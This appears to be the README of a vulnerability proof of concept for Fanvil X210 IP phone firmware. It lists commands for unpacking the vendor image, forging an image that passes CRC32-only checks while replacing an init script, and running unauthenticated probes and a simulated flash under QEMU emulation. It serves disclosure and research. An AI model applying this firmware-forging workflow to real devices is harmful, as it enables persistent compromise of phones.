# B10-16 PoC — Fanvil X210 (x210-6924-P0.18.21-2.0.5)

All steps run on the Tsinghua server; write only inside a scratch directory.

## 1. Unpack (ubi-reader from `~/.conda/envs/iotverify`)

```sh
python3 -I poc/unpack.py x210-6924-P0.18.21-2.0.5-3305T2020-05-09-20.10.28.z _work
# rootfs: _work/vol/4294967295/rootfs ; device-node list: _work/devices.json
```

## 2. Forge an image that passes the vendor checks (CRC32 only)

```sh
python3 -I poc/forge_image.py x210-6924-P0.18.21-2.0.5-3305T2020-05-09-20.10.28.z _work/img/forged.z
# sha256 e6f5969dd8d7e04cf91efa4f483b064da33f3b3fa57ae88aa57c858ef02b6b55 ; replaces /etc/init.d/local
python3 -I poc/emu/extract_payload.py _work/img/forged.z _work/lab     # forged-inner.bin, forged-root.bin
```

## 3. Full-system emulation

```sh
python3 -I poc/emu/mkptable.py _work/lab/parttable.bin
R=_work/vol/4294967295/rootfs
clang --target=armv7-linux-gnueabi -march=armv7-a -fuse-ld=lld -marm -nostdlib -shared -fPIC \
  -fno-stack-protector -fno-builtin -Wl,--hash-style=sysv -Wl,--build-id=none -L$R/lib -l:libdl.so.2 \
  -o _work/lab/mtdfake.so poc/emu/mtdfake.c
cp poc/emu/flash.sh poc/emu/verify.sh _work/lab/ && chmod 755 _work/lab/*.sh
python3 -I poc/emu/vm_poc.py --rootfs $R --devices _work/devices.json \
  --modules ~/datasets/kernels/arm_virt/modules \
  --vendor-z x210-6924-P0.18.21-2.0.5-3305T2020-05-09-20.10.28.z --forged-z _work/img/forged.z \
  --out _work/run --stage 2 --lab-extra _work/lab/flash.sh=/lab/flash.sh --lab-extra _work/lab/verify.sh=/lab/verify.sh \
  --lab-extra _work/lab/mtdfake.so=/lab/mtdfake.so --lab-extra _work/lab/parttable.bin=/lab/parttable.bin \
  --lab-extra _work/lab/forged-root.bin=/lab/forged-root.bin      # enables the in-guest byte comparison
```

`--stage 1` runs only the unauthenticated probes against the stock vendor boot (no flash: the updater stops at
`cannot read partition table`). The driver closes QEMU and writes every response, the serial console log and the
guest command output into `--out`. `poc/emu/evidence/run8_*` is the recorded run used in the report.

## Files

- `forge_image.py`, `unpack.py` — image tooling (Python standard library + ubi-reader)
- `annot_cgi.py` — annotated listing of the stripped CGI (`llvm-objdump -d --triple=armv7-linux-gnueabi` output)
- `emu/vm_poc.py` — QEMU driver (initramfs builder + HTTP client), `emu/flash.sh`, `emu/verify.sh` — guest scripts
- `emu/mtdfake.c` — LD_PRELOAD shim that presents regular files as NAND MTD partitions, `emu/mkptable.py` — fake partition table,
  `emu/extract_payload.py` — inner image / rootfs payload of a forged `.z`
- `emu/evidence/` — raw outputs: HTTP responses (`*.http`), serial console logs, guest netstat/ps, verify output, forging log
